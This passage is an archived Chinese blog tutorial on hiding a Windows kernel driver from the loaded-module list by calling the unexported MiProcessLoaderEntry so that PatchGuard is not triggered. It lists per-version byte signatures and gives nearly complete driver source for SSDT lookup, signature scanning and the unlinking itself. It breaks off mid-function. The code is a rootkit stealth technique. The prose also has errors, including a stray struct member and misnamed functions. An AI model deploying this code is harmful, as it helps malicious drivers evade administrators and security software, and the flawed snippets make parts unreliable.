---
title: WindowsAPI编程核心技术-过PatchGuard防护
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/05/30/WindowsAPI%E7%BC%96%E7%A8%8B%E6%A0%B8%E5%BF%83%E6%8A%80%E6%9C%AF-%E8%BF%87PatchGuard%E9%98%B2%E6%8A%A4
published_at: '2024-05-30'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- Win内核安全
summary: WindowsAPI编程核心技术-过PatchGuard防护驱动隐藏过PatchGuard摘链未导出函数MiProcessLoaderEntry从全局链表中插入或删除一个模块，操作时同样设置PatchGuard监控的全局数据，所以不会触发PatchGuard导致蓝屏。声明如下：
  12345NTSTATUS __stdc...
license: 版权归原作者所有
content_hash: sha256:a9323bbf05fca903a50eace42ff75066eb7cb2cbb6ccab08ff8f3aa1ecfc7f5d
---

> **原文标题**：WindowsAPI编程核心技术-过PatchGuard防护
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/05/30/WindowsAPI%E7%BC%96%E7%A8%8B%E6%A0%B8%E5%BF%83%E6%8A%80%E6%9C%AF-%E8%BF%87PatchGuard%E9%98%B2%E6%8A%A4>
> **发布日期**：2024-05-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 驱动隐藏过PatchGuard

### 摘链

未导出函数`MiProcessLoaderEntry`从全局链表中插入或删除一个模块，操作时同样设置PatchGuard监控的全局数据，所以不会触发PatchGuard导致蓝屏。声明如下：

```c++
NTSTATUS __stdcall MiProcessLoaderEntry(
    PVOID pList, //双向链表
    BOOLEAN bOperate //操作标志 TRUE插入链表 FALSE删除链表
); //x86
NTSTATUS __fastcall MiProcessLoaderEntry(PVOID pList,BOOLEAN bOperate); //x64
```

对Ntoskrnl.exe丢IDA进行分析，对导出函数`NtSetSystemInformation`内存特征码扫描定位未导出函数`MmLoadSystemImage`地址。

对于x86和x64的Windows 7和Windows 8.1，在`MmLoadSystemImage`函数内存中扫描定位`MiProcessLoaderEntry`函数地址。

对于x86和x64的Windows 10，在`MmLoadSystemImage`中定位`MiConstructLoaderEntry`未导出函数，再从中扫描定位`MiProcessLoaderEntry`函数地址。

在导出函数`NtSetSystemImformation`中定位未导出函数`MmLoadSystemInformation`特征码：

|  | Windows 7 | Windows 8.1 | Windows 10 |
| --- | --- | --- | --- |
| x86 | D850E8 | 8D8510FFFFFF50E8 | 8D8504FFFFFF50E8 |
| x64 | 488D4C2438E8 | 488D8C2400020000E8 | 488D8C2448020000E8 |

在未导出函数`MmLoadSystemImage`中定位未导出函数`MiProcessLoaderEntry`特征码：

|  | Windows 7 | Windows 8.1 | Windows 10 |
| --- | --- | --- | --- |
| x86 | 6A0156E8 | 8974241C8BCFE8 | 8D54244C50E8/8BCB42E8 |
| x64 | BA01000000488BCDE8 | 4183CC04E8 | 488BCF89442420E8/BA01000000488BCFE8 |

### 驱动隐藏

驱动对象结构体DRIVER_OBJECT的结构如下：

```c++
typedef struct _DRIVER_OBJECT {
    CSHORT Type;
    CSHORT Size;
    PDEVICE_OBJECT DeviceObject;
    ULONG Flags;
    PVOID DriverStart;
    ULONG DriverSize;
    PVOID DriverSection;
    PDRIVER_EXTENSION DriverExtension;
    UNICODE_STRING DriverName;
    PUNICODE_STRING HardwareDatabase;
    PFAST_IO_DISPATCH FastIoDispatch;
    PDRIVER_INITIALIZE DriverInit;
    PDRIVER_STARTIO DriverStartIo;
    PDRIVER_UNLOAD DriverUnload;
    PDRIVER_DISPATCH MajorFunction[IRP_MJ_MAXIMUM_FUNCTION + 1];
    DRIVER_OBJECT;
} DRIVER_OBJECT;
```

重点在DriverSection域上，结构体LDR_DATA_TABLE_ENTRY结构体不公开但长这样：

```c++
#ifndef _WIN64 //注意对齐大小 否则出错
    #pragma pack(1)
#endif
typedef struct _LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks; //上一个或下一个内核驱动模块LDR_DATA_TABLE_ENTRY结构体
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllname;
    UNICODE_STRING BaseDllName;
    ULONG Flags;
    USHORT LoadCount;
    USHORT TlsIndex;
    union {
        LIST_ENTRY HashLinks;
        struct {
            PVOID SectionPointer;
            ULONG CheckSum;
        };
    };
    union {
        ULONG TimeDateStamp;
        PVOID LoadedImports;
    };
    PVOID EntryPointActivationContext;
    PVOID PatchInformation;
    LIST_ENTRY ForwarderLinks;
    LIST_ENTRY ServiceTagLinks;
    LIST_ENTRY StaticLinks;
} LDR_DATA_TABLE_ENTRY,*PLDR_DATA_TABLE_ENTRY;
#ifndef _WIN64
    #pragma pack()
#endif
```

这里面记录了驱动模块的加载基址、路径、名称等信息。因为DRIVER_OBJECT整个都是PatchGuard的重点保护内存数据，所以用`MiProcessLoaderEntry`进行摘链实现驱动隐藏。

```c++
// 驱动模块隐藏(Bypass Patch Guard)
BOOLEAN HideDriver_Bypass_PatchGuard(PDRIVER_OBJECT pDriverObject, UNICODE_STRING ustrHideDriverName) {
    // 从PDRIVER_OBJECT获取DriverSection，便可获得驱动模块链表
    PLDR_DATA_TABLE_ENTRY pDriverData = (PLDR_DATA_TABLE_ENTRY)pDriverObject->DriverSection;
    typedef_MiProcessLoaderEntry MiProcessLoaderEntry = NULL;
    // 获取 MiProcessLoaderEntry 函数地址
    MiProcessLoaderEntry = GetFuncAddr_MiProcessLoaderEntry();
    if (NULL == MiProcessLoaderEntry) {
        DbgPrint("GetFuncAddr_MiProcessLoaderEntry Error!");
        return FALSE;
    };
    DbgPrint("MiProcessLoaderEntry=0x%p", MiProcessLoaderEntry);
    // 开始遍历双向链表
    PLDR_DATA_TABLE_ENTRY pFirstDriverData = pDriverData;
    do {
        if ((0 < pDriverData->BaseDllName.Length) || (0 < pDriverData->FullDllName.Length))
            // 判断是否为隐藏的驱动模块
            if (RtlEqualUnicodeString(&pDriverData->BaseDllName, &ustrHideDriverName, TRUE)) {
                // 摘链隐藏(Bypass Patch Guard)
                MiProcessLoaderEntry((PVOID)pDriverData, FALSE);
                DbgPrint("[Hide Driver]%wZ\n", &pDriverData->BaseDllName);
                break;
            };
        // 下一个
        pDriverData = (PLDR_DATA_TABLE_ENTRY)pDriverData->InLoadOrderLinks.Flink;
    } while (pFirstDriverData != pDriverData);
    return TRUE;
};
```

### 源代码

Driver.h：

```c++
#ifndef _DRIVER_H_
#define _DRIVER_H_

#include <ntddk.h>

VOID DriverUnload(PDRIVER_OBJECT pDriverObject);
NTSTATUS DriverDefaultHandle(PDEVICE_OBJECT pDevObj, PIRP pIrp);

#endif
```

EnumDriver.h：

```c++
#ifndef _DRIVER_ENUM_H_
#define _DRIVER_ENUM_H_

#include <ntddk.h>

// 注意32位与64位的对齐大小
#ifndef _WIN64
    #pragma pack(1)
#endif

typedef struct _LDR_DATA_TABLE_ENTRY
{
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
    ULONG Flags;
    USHORT LoadCount;
    USHORT TlsIndex;
    union
    {
        LIST_ENTRY HashLinks;
        struct
        {
            PVOID SectionPointer;
            ULONG CheckSum;
        };
    };
    union
    {
        ULONG TimeDateStamp;
        PVOID LoadedImports;
    };
    PVOID EntryPointActivationContext;
    PVOID PatchInformation;
    LIST_ENTRY ForwarderLinks;
    LIST_ENTRY ServiceTagLinks;
    LIST_ENTRY StaticLinks;
} LDR_DATA_TABLE_ENTRY, *PLDR_DATA_TABLE_ENTRY;

#ifndef _WIN64
    #pragma pack()
#endif

// 驱动模块遍历
BOOLEAN EnumDriver(PDRIVER_OBJECT pDriverObject);

// 驱动模块隐藏(Bypass Patch Guard)
BOOLEAN HideDriver_Bypass_PatchGuard(PDRIVER_OBJECT pDriverObject, UNICODE_STRING ustrHideDriverName);

#endif
```

GetMiProcessLoaderEntry.h：

```c++
#ifndef _GET_MIPROCESSLOADERENTRY_H_
#define _GET_MIPROCESSLOADERENTRY_H_

#include <ntddk.h>

#ifndef _WIN64
    // 32
    typedef NTSTATUS(__stdcall *typedef_MiProcessLoaderEntry)(PVOID, BOOLEAN);
#else
    // 64
    typedef NTSTATUS(__fastcall *typedef_MiProcessLoaderEntry)(PVOID, BOOLEAN);
#endif

// 从 MmLoadSystemImage 中获取对应的 MiProcessLoaderEntry 特征码
// 其中, 32和64位的 Win7, Win8.1 直接从 MmLoadSystemImage 中搜索 MiProcessLoaderEntry
// 32和64位的 Win10 需要从 MmLoadSystemImage 中搜索 MiConstructLoaderEntry, 再从 MiConstructLoaderEntry 中搜索 MiProcessLoaderEntry
PVOID GetFuncAddr_MiProcessLoaderEntry();

// 从 NtSetSystemInformation 中获取 MmLoadSystemImage 函数地址
PVOID GetFuncAddr_MmLoadSystemImage();

// 搜索特征码
PVOID SearchSpecialCode(PVOID pSearchBeginAddr, ULONG ulSearchLength, PUCHAR pSpecialCode, ULONG ulSpecialCodeLength);

#endif
```

SSDTFunction.h：

```c++
#ifndef _SSDT_FUNCTION_H_
#define _SSDT_FUNCTION_H_

#include <ntddk.h>
#include <ntimage.h>

#ifndef _WIN64
    // 32 Bits
    #pragma pack(1)
    typedef struct _SERVICE_DESCIPTOR_TABLE
    {
        PULONG ServiceTableBase;		  // SSDT基址
        PULONG ServiceCounterTableBase;   // SSDT中服务被调用次数计数器
        ULONG NumberOfService;            // SSDT服务个数
        PUCHAR ParamTableBase;		      // 系统服务参数表基址
    }SSDTEntry, *PSSDTEntry;
#pragma pack()
    // 直接获取 SSDT
    extern SSDTEntry __declspec(dllimport) KeServiceDescriptorTable;

#else
    // 64 Bits
    #pragma pack(1)
    typedef struct _SERVICE_DESCIPTOR_TABLE
    {
        PULONG ServiceTableBase;		  // SSDT基址
        PVOID ServiceCounterTableBase; // SSDT中服务被调用次数计数器
        ULONGLONG NumberOfService;     // SSDT服务个数
        PVOID ParamTableBase;		  // 系统服务参数表基址
    }SSDTEntry, *PSSDTEntry;
    #pragma pack()

#endif

// 获取 SSDT 函数地址
PVOID GetSSDTFunction(PCHAR pszFunctionName);

// 32位, 直接获取导出地址; 64位, 根据特征码, 从 KiSystemCall64 中获取 SSDT 地址
PVOID GetSSDTAddress();

// 从 ntdll.dll 中获取 SSDT 函数索引号
ULONG GetSSDTFunctionIndex(UNICODE_STRING ustrDllFileName, PCHAR pszFunctionName);
// 内存映射文件
NTSTATUS DllFileMap(UNICODE_STRING ustrDllFileName, HANDLE *phFile, HANDLE *phSection, PVOID *ppBaseAddress);
// 根据导出表获取导出函数地址, 从而获取 SSDT 函数索引号
ULONG GetIndexFromExportTable(PVOID pBaseAddress, PCHAR pszFunctionName);

#endif
```

Driver.c：

```c++
#include "Driver.h"
#include "EnumDriver.h"

NTSTATUS DriverEntry(PDRIVER_OBJECT pDriverObject, PUNICODE_STRING pRegPath)
{
    DbgPrint("Enter DriverEntry\n");

    NTSTATUS status = STATUS_SUCCESS;
    pDriverObject->DriverUnload = DriverUnload;
    for (ULONG i = 0; i < IRP_MJ_MAXIMUM_FUNCTION; i++)
    {
        pDriverObject->MajorFunction[i] = DriverDefaultHandle;
    }

    // 遍历驱动模块
    EnumDriver(pDriverObject);

    // 驱动模块隐藏(Bypass Patch Guard)
    UNICODE_STRING ustrDriverName;
    RtlInitUnicodeString(&ustrDriverName, L"EnumDriver_Test.sys");
    HideDriver_Bypass_PatchGuard(pDriverObject, ustrDriverName);

    DbgPrint("Leave DriverEntry\n");
    return status;
}

VOID DriverUnload(PDRIVER_OBJECT pDriverObject)
{
}

NTSTATUS DriverDefaultHandle(PDEVICE_OBJECT pDevObj, PIRP pIrp)
{
    NTSTATUS status = STATUS_SUCCESS;
    pIrp->IoStatus.Status = status;
    pIrp->IoStatus.Information = 0;
    IoCompleteRequest(pIrp, IO_NO_INCREMENT);

    return status;
}
```

EnumDriver.c：

```c++
#include "EnumDriver.h"
#include "GetMiProcessLoaderEntry.h"

// 驱动模块遍历
BOOLEAN EnumDriver(PDRIVER_OBJECT pDriverObject)
{
    // 从PDRIVER_OBJECT获取DriverSection，便可获得驱动模块链表
    PLDR_DATA_TABLE_ENTRY pDriverData = (PLDR_DATA_TABLE_ENTRY)pDriverObject->DriverSection;
    // 开始遍历双向链表
    PLDR_DATA_TABLE_ENTRY pFirstDriverData = pDriverData;
    do
    {
        if ((0 < pDriverData->BaseDllName.Length) ||
            (0 < pDriverData->FullDllName.Length))
        {
            // 显示
            DbgPrint("BaseDllName=%ws,\tDllBase=0x%p,\tSizeOfImage=0x%X,\tFullDllName=%ws\n",
                pDriverData->BaseDllName.Buffer, pDriverData->DllBase,
                pDriverData->SizeOfImage, pDriverData->FullDllName.Buffer);
        }
        // 下一个
        pDriverData = (PLDR_DATA_TABLE_ENTRY)pDriverData->InLoadOrderLinks.Flink;

    } while (pFirstDriverData != pDriverData);

    return TRUE;
}

// 驱动模块隐藏(Bypass Patch Guard)
BOOLEAN HideDriver_Bypass_PatchGuard(PDRIVER_OBJECT pDriverObject, UNICODE_STRING ustrHideDriverName)
{
    // 从PDRIVER_OBJECT获取DriverSection，便可获得驱动模块链表
    PLDR_DATA_TABLE_ENTRY pDriverData = (PLDR_DATA_TABLE_ENTRY)pDriverObject->DriverSection;
    typedef_MiProcessLoaderEntry MiProcessLoaderEntry = NULL;

    // 获取 MiProcessLoaderEntry 函数地址
    MiProcessLoaderEntry = GetFuncAddr_MiProcessLoaderEntry();
    if (NULL == MiProcessLoaderEntry)
    {
        DbgPrint("GetFuncAddr_MiProcessLoaderEntry Error!");
        return FALSE;
    }
    DbgPrint("MiProcessLoaderEntry=0x%p", MiProcessLoaderEntry);

    // 开始遍历双向链表
    PLDR_DATA_TABLE_ENTRY pFirstDriverData = pDriverData;
    do
    {
        if ((0 < pDriverData->BaseDllName.Length) ||
            (0 < pDriverData->FullDllName.Length))
        {
            // 判断是否为隐藏的驱动模块
            if (RtlEqualUnicodeString(&pDriverData->BaseDllName, &ustrHideDriverName, TRUE))
            {
                // 摘链隐藏(Bypass Patch Guard)
                MiProcessLoaderEntry((PVOID)pDriverData, FALSE);
                DbgPrint("[Hide Driver]%wZ\n", &pDriverData->BaseDllName);
                break;
            }
        }
        // 下一个
        pDriverData = (PLDR_DATA_TABLE_ENTRY)pDriverData->InLoadOrderLinks.Flink;

    } while (pFirstDriverData != pDriverData);

    return TRUE;
}
```

GetMiProcessLoaderEntry.c：

```c++
#include "GetMiProcessLoaderEntry.h"
#include "SSDTFunction.h"

// 从 MmLoadSystemImage 中获取对应的 MiProcessLoaderEntry 特征码
// 其中, 32和64位的 Win7, Win8.1 直接从 MmLoadSystemImage 中搜索 MiProcessLoaderEntry
// 32和64位的 Win10 需要从 MmLoadSystemImage 中搜索 MiConstructLoaderEntry, 再从 MiConstructLoaderEntry 中搜索 MiProcessLoaderEntry
PVOID GetFuncAddr_MiProcessLoaderEntry()
{
    NTSTATUS status = STATUS_SUCCESS;
    RTL_OSVERSIONINFOW osVersionInfo = { 0 };
    PVOID pMmLoadSystemImage = NULL;
    PVOID pMiConstructLoaderEntry = NULL;
    PVOID pMiProcessLoaderEntry = NULL;
    UCHAR pSpecialCode[256] = { 0 };
    ULONG ulSpecialCodeLength = 256;
    ULONG ulSearchLength = 0x1000;
    PVOID pSearchResultAddr = NULL;
    LONG lOffset = 0;
    RtlZeroMemory(pSpecialCode, ulSpecialCodeLength);

    // 从 NtSetSystemInformation 中获取 MmLoadSystemImage 函数地址
    pMmLoadSystemImage = GetFuncAddr_MmLoadSystemImage();
    if (NULL == pMmLoadSystemImage)
    {
        return pMiProcessLoaderEntry;
    }
    DbgPrint("pMmLoadSystemImage[0x%p]\n", pMmLoadSystemImage);

    // 获取系统版本信息
    RtlGetVersion(&osVersionInfo);
    if (6 == osVersionInfo.dwMajorVersion)
    {
        // Win7
        if (1 == osVersionInfo.dwMinorVersion)
        {
#ifndef _WIN64
            // 32 Bits
            pSpecialCode[0] = 0x6a;
            pSpecialCode[1] = 0x01;
            pSpecialCode[2] = 0x56;
            pSpecialCode[3] = 0xe8;
            ulSpecialCodeLength = 4;
#else
            // 64 Bits
            pSpecialCode[0] = 0xba;
            pSpecialCode[1] = 0x01;
            pSpecialCode[2] = 0x00;
            pSpecialCode[3] = 0x00;
            pSpecialCode[4] = 0x00;
            pSpecialCode[5] = 0x48;
            pSpecialCode[6] = 0x8b;
            pSpecialCode[7] = 0xcd;
            pSpecialCode[8] = 0xe8;
            ulSpecialCodeLength = 9;
#endif
        }
        // Win8
        else if (2 == osVersionInfo.dwMinorVersion)
        {

        }
        // Win8.1
        else if (3 == osVersionInfo.dwMinorVersion)
        {
#ifndef _WIN64
            // 32 Bits
            pSpecialCode[0] = 0x89;
            pSpecialCode[1] = 0x74;
            pSpecialCode[2] = 0x24;
            pSpecialCode[3] = 0x1c;
            pSpecialCode[4] = 0x8b;
            pSpecialCode[5] = 0xcf;
            pSpecialCode[6] = 0xe8;
            ulSpecialCodeLength = 7;
#else
            // 64 Bits
            pSpecialCode[0] = 0x41;
            pSpecialCode[1] = 0x83;
            pSpecialCode[2] = 0xcc;
            pSpecialCode[3] = 0x04;
            pSpecialCode[4] = 0xe8;
            ulSpecialCodeLength = 5;
#endif
        }
    }
    // Win10
    else if (10 == osVersionInfo.dwMajorVersion)
    {
        // 先获取 MiConstructLoaderEntry, 再获取 MiProcessLoaderEntry
#ifndef _WIN64
        // 32 Bits
        pSpecialCode[0] = 0x8d;
        pSpecialCode[1] = 0x54;
        pSpecialCode[2] = 0x24;
        pSpecialCode[3] = 0x4c;
        pSpecialCode[4] = 0x50;
        pSpecialCode[5] = 0xe8;
        ulSpecialCodeLength = 6;
        // 搜索特征码
        pSearchResultAddr = SearchSpecialCode(pMmLoadSystemImage, ulSearchLength, pSpecialCode, ulSpecialCodeLength);
        if (NULL == pSearchResultAddr)
        {
            return pMiProcessLoaderEntry;
        }
        // 获取偏移值
        lOffset = *(LONG *)((PUCHAR)pSearchResultAddr + ulSpecialCodeLength);
        // 计算地址(跳转地址 = 下一条指令地址 + 跳转偏移)
        pMiConstructLoaderEntry = (PVOID)(((PUCHAR)pSearchResultAddr + ulSpecialCodeLength + sizeof(LONG)) + lOffset);
        // 继续搜索
        pSpecialCode[0] = 0x8b;
        pSpecialCode[1] = 0xcb;
        pSpecialCode[2] = 0x42;
        pSpecialCode[3] = 0xe8;
        ulSpecialCodeLength = 4;
        pMmLoadSystemImage = pMiConstructLoaderEntry;
#else
        // 64 Bits
        pSpecialCode[0] = 0x48;
        pSpecialCode[1] = 0x8b;
        pSpecialCode[2] = 0xcf;
        pSpecialCode[3] = 0x89;
        pSpecialCode[4] = 0x44;
        pSpecialCode[5] = 0x24;
        pSpecialCode[6] = 0x20;
        pSpecialCode[7] = 0xe8;
        ulSpecialCodeLength = 8;
        // 搜索特征码
        pSearchResultAddr = SearchSpecialCode(pMmLoadSystemImage, ulSearchLength, pSpecialCode, ulSpecialCodeLength);
        if (NULL == pSearchResultAddr)
        {
            return pMiProcessLoaderEntry;
        }
        // 获取偏移值
        lOffset = *(LONG *)((PUCHAR)pSearchResultAddr + ulSpecialCodeLength);
        // 计算地址(跳转地址 = 下一条指令地址 + 跳转偏移)
        pMiConstructLoaderEntry = (PVOID)(((PUCHAR)pSearchResultAddr + ulSpecialCodeLength + sizeof(LONG)) + lOffset);
        // 继续搜索
        pSpecialCode[0] = 0xba;
        pSpecialCode[1] = 0x01;
        pSpecialCode[2] = 0x00;
        pSpecialCode[3] = 0x00;
        pSpecialCode[4] = 0x00;
        pSpecialCode[5] = 0x48;
        pSpecialCode[6] = 0x8b;
        pSpecialCode[7] = 0xcf;
        pSpecialCode[8] = 0xe8;
        ulSpecialCodeLength = 9;
        pMmLoadSystemImage = pMiConstructLoaderEntry;
#endif
    }

    // 搜索特征码
    pSearchResultAddr = SearchSpecialCode(pMmLoadSystemImage, ulSearchLength, pSpecialCode, ulSpecialCodeLength);
    if (NULL == pSearchResultAddr)
    {
        return pMiProcessLoaderEntry;
    }
    // 获取偏移值
    lOffset = *(LONG *)((PUCHAR)pSearchResultAddr + ulSpecialCodeLength);
    // 计算地址(跳转地址 = 下一条指令地址 + 跳转偏移)
    pMiProcessLoaderEntry = (PVOID)(((PUCHAR)pSearchResultAddr + ulSpecialCodeLength + sizeof(LONG)) + lOffset);

    return pMiProcessLoaderEntry;
}

// 从 NtSetSystemInformation 中获取 MmLoadSystemImage 函数地址
PVOID GetFuncAddr_MmLoadSystemImage()
{
    NTSTATUS status = STATUS_SUCCESS;
    RTL_OSVERSIONINFOW osVersionInfo = { 0 };
    PVOID pNtSetSystemInformation = NULL;
    PVOID pMmLoadSystemImage = NULL;
    UCHAR pSpecialCode[256] = { 0 };
    ULONG ulSpecialCodeLength = 256;
    ULONG ulSearchLength = 0x1000;
    PVOID pSearchResultAddr = NULL;
    LONG lOffset = 0;
    RtlZeroMemory(pSpecialCode, ulSpecialCodeLength);

    // 从 SSDT 中获取 NtSetSystemInformation 函数地址
    pNtSetSystemInformation = GetSSDTFunction("NtSetSystemInformation");
    if (NULL == pNtSetSystemInformation)
    {
        return pMmLoadSystemImage;
    }

    // 获取系统版本信息
    RtlGetVersion(&osVersionInfo);
    if (6 == osVersionInfo.dwMajorVersion)
    {
        // Win7
        if (1 == osVersionInfo.dwMinorVersion)
        {
#ifndef _WIN64
            // 32 Bits
            pSpecialCode[0] = 0xd8;
            pSpecialCode[1] = 0x50;
            pSpecialCode[2] = 0xe8;
            ulSpecialCodeLength = 3;
#else
            // 64 Bits
            pSpecialCode[0] = 0x48;
            pSpecialCode[1] = 0x8d;
            pSpecialCode[2] = 0x4c;
            pSpecialCode[3] = 0x24;
            pSpecialCode[4] = 0x38;
            pSpecialCode[5] = 0xe8;
            ulSpecialCodeLength = 6;
#endif
        }
        // Win8
        else if (2 == osVersionInfo.dwMinorVersion)
        {

        }
        // Win8.1
        else if (3 == osVersionInfo.dwMinorVersion)
        {
#ifndef _WIN64
            // 32 Bits
            pSpecialCode[0] = 0x8d;
            pSpecialCode[1] = 0x85;
            pSpecialCode[2] = 0x10;
            pSpecialCode[3] = 0xff;
            pSpecialCode[4] = 0xff;
            pSpecialCode[5] = 0xff;
            pSpecialCode[6] = 0x50;
            pSpecialCode[7] = 0xe8;
            ulSpecialCodeLength = 8;
#else
            // 64 Bits
            pSpecialCode[0] = 0x48;
            pSpecialCode[1] = 0x8d;
            pSpecialCode[2] = 0x8c;
            pSpecialCode[3] = 0x24;
            pSpecialCode[4] = 0x00;
            pSpecialCode[5] = 0x02;
            pSpecialCode[6] = 0x00;
            pSpecialCode[7] = 0x00;
            pSpecialCode[8] = 0xe8;
            ulSpecialCodeLength = 9;
#endif
        }
    }
    // Win10
    else if (10 == osVersionInfo.dwMajorVersion)
    {
#ifndef _WIN64
        // 32 Bits
        pSpecialCode[0] = 0x8d;
        pSpecialCode[1] = 0x85;
        pSpecialCode[2] = 0x04;
        pSpecialCode[3] = 0xff;
        pSpecialCode[4] = 0xff;
        pSpecialCode[5] = 0xff;
        pSpecialCode[6] = 0x50;
        pSpecialCode[7] = 0xe8;
        ulSpecialCodeLength = 8;
#else
        // 64 Bits
        pSpecialCode[0] = 0x48;
        pSpecialCode[1] = 0x8d;
        pSpecialCode[2] = 0x8c;
        pSpecialCode[3] = 0x24;
        pSpecialCode[4] = 0x48;
        pSpecialCode[5] = 0x02;
        pSpecialCode[6] = 0x00;
        pSpecialCode[7] = 0x00;
        pSpecialCode[8] = 0xe8;
        ulSpecialCodeLength = 9;
#endif
    }

    // 搜索特征码
    pSearchResultAddr = SearchSpecialCode(pNtSetSystemInformation, ulSearchLength, pSpecialCode, ulSpecialCodeLength);
    if (NULL == pSearchResultAddr)
    {
        return pMmLoadSystemImage;
    }
    // 获取偏移值
    lOffset = *(LONG *)((PUCHAR)pSearchResultAddr + ulSpecialCodeLength);
    // 计算地址(跳转地址 = 下一条指令地址 + 跳转偏移)
    pMmLoadSystemImage = (PVOID)(((PUCHAR)pSearchResultAddr + ulSpecialCodeLength + sizeof(LONG)) + lOffset);

    return pMmLoadSystemImage;
}

// 搜索特征码
PVOID SearchSpecialCode(PVOID pSearchBeginAddr, ULONG ulSearchLength, PUCHAR pSpecialCode, ULONG ulSpecialCodeLength)
{
    PVOID pDestAddr = NULL;
    PUCHAR pBeginAddr = (PUCHAR)pSearchBeginAddr;
    PUCHAR pEndAddr = pBeginAddr + ulSearchLength;
    PUCHAR i = NULL;
    ULONG j = 0;

    for (i = pBeginAddr; i <= pEndAddr; i++)
    {
        // 遍历特征码
        for (j = 0; j < ulSpecialCodeLength; j++)
        {
            // 判断地址是否有效
            if (FALSE == MmIsAddressValid((PVOID)(i + j)))
            {
                break;;
            }
            // 匹配特征码
            if (*(PUCHAR)(i + j) != pSpecialCode[j])
            {
                break;
            }
        }
        // 匹配成功
        if (j >= ulSpecialCodeLength)
        {
            pDestAddr = (PVOID)i;
            break;
        }
    }

    return pDestAddr;
}
```

SSDTFunction.c：

```c++
#include "SSDTFunction.h"

// 获取 SSDT 函数地址
PVOID GetSSDTFunction(PCHAR pszFunctionName)
{
    UNICODE_STRING ustrDllFileName;
    ULONG ulSSDTFunctionIndex = 0;
    PVOID pFunctionAddress = NULL;
    PSSDTEntry pServiceDescriptorTable = NULL;
    ULONG ulOffset = 0;

    RtlInitUnicodeString(&ustrDllFileName, L"\\??\\C:\\Windows\\System32\\ntdll.dll");
    // 从 ntdll.dll 中获取 SSDT 函数索引号
    ulSSDTFunctionIndex = GetSSDTFunctionIndex(ustrDllFileName, pszFunctionName);

    //32位, 直接获取导出地址; 64位, 根据特征码, 从 KiSystemCall64 中获取 SSDT 地址
    pServiceDescriptorTable = GetSSDTAddress();

    // 根据索引号, 从SSDT表中获取对应函数偏移地址并计算出函数地址
#ifndef _WIN64
    // 32 Bits
    pFunctionAddress = (PVOID)pServiceDescriptorTable->ServiceTableBase[ulSSDTFunctionIndex];
#else
    // 64 Bits
    ulOffset = pServiceDescriptorTable->ServiceTableBase[ulSSDTFunctionIndex] >> 4;
    pFunctionAddress = (PVOID)((PUCHAR)pServiceDescriptorTable->ServiceTableBase + ulOffset);
#endif

    // 显示
    DbgPrint("[%s][SSDT Addr:0x%p][Index:%d][Address:0x%p]\n", pszFunctionName, pServiceDescriptorTable, ulSSDTFunctionIndex, pFunctionAddress);

    return pFunctionAddress;
}

// 32位, 直接获取导出地址; 64位, 根据特征码, 从 KiSystemCall64 中获取 SSDT 地址
PVOID GetSSDTAddress()
{
    PVOID pServiceDescriptorTable = NULL;
    PVOID pKiSystemCall64 = NULL;
    UCHAR ulCode1 = 0;
    UCHAR ulCode2 = 0;
    UCHAR ulCode3 = 0;
    // 注意使用有符号整型
    LONG lOffset = 0;

#ifndef _WIN64
    // 32 Bits
    pServiceDescriptorTable = (PVOID)(&KeServiceDescriptorTable);
#else
    // 64 Bits
    // 获取 KiSystemCall64 函数地址
    pKiSystemCall64 = (PVOID)__readmsr(0xC0000082);
    // 搜索特征码 4C8D15
    for (ULONG i = 0; i < 1024; i++)
    {
        // 获取内存数据
        ulCode1 = *((PUCHAR)((PUCHAR)pKiSystemCall64 + i));
        ulCode2 = *((PUCHAR)((PUCHAR)pKiSystemCall64 + i + 1));
        ulCode3 = *((PUCHAR)((PUCHAR)pKiSystemCall64 + i + 2));
        // 判断
        if (0x4C == ulCode1 &&
            0x8D == ulCode2 &&
            0x15 == ulCode3)
        {
            // 获取偏移
            lOffset = *((PLONG)((PUCHAR)pKiSystemCall64 + i + 3));
            // 根据偏移计算地址
            pServiceDescriptorTable = (PVOID)(((PUCHAR)pKiSystemCall64 + i) + 7 + lOffset);
            break;
        }
    }
#endif

    return pServiceDescriptorTable;
}

// 从 ntdll.dll 中获取 SSDT 函数索引号
ULONG GetSSDTFunctionIndex(UNICODE_STRING ustrDllFileName, PCHAR pszFunctionName)
{
    ULONG ulFunctionIndex = 0;
    NTSTATUS status = STATUS_SUCCESS;
    HANDLE hFile = NULL;
    HANDLE hSection = NULL;
    PVOID pBaseAddress = NULL;

    // 内存映射文件
    status = DllFileMap(ustrDllFileName, &hFile, &hSection, &pBaseAddress);
    if (!NT_SUCCESS(status))
    {
        KdPrint(("DllFileMap Error!\n"));
        return ulFunctionIndex;
    }

    // 根据导出表获取导出函数地址, 从而获取 SSDT 函数索引号
    ulFunctionIndex = GetIndexFromExportTable(pBaseAddress, pszFunctionName);

    // 释放
    ZwUnmapViewOfSection(NtCurrentProcess(), pBaseAddress);
    ZwClose(hSection);
    ZwClose(hFile);

    return ulFunctionIndex;
}

// 内存映射文件
NTSTATUS DllFileMap(UNICODE_STRING ustrDllFileName, HANDLE *phFile, HANDLE *phSection, PVOID *ppBaseAddress)
{
    NTSTATUS status = STATUS_SUCCESS;
    HANDLE hFile = NULL;
    HANDLE hSection = NULL;
    OBJECT_ATTRIBUTES objectAttributes = { 0 };
    IO_STATUS_BLOCK iosb = { 0 };
    PVOID pBaseAddress = NULL;
    SIZE_T viewSize = 0;
    // 打开 DLL 文件, 并获取文件句柄
    InitializeObjectAttributes(&objectAttributes, &ustrDllFileName, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    status = ZwOpenFile(&hFile, GENERIC_READ, &objectAttributes, &iosb,
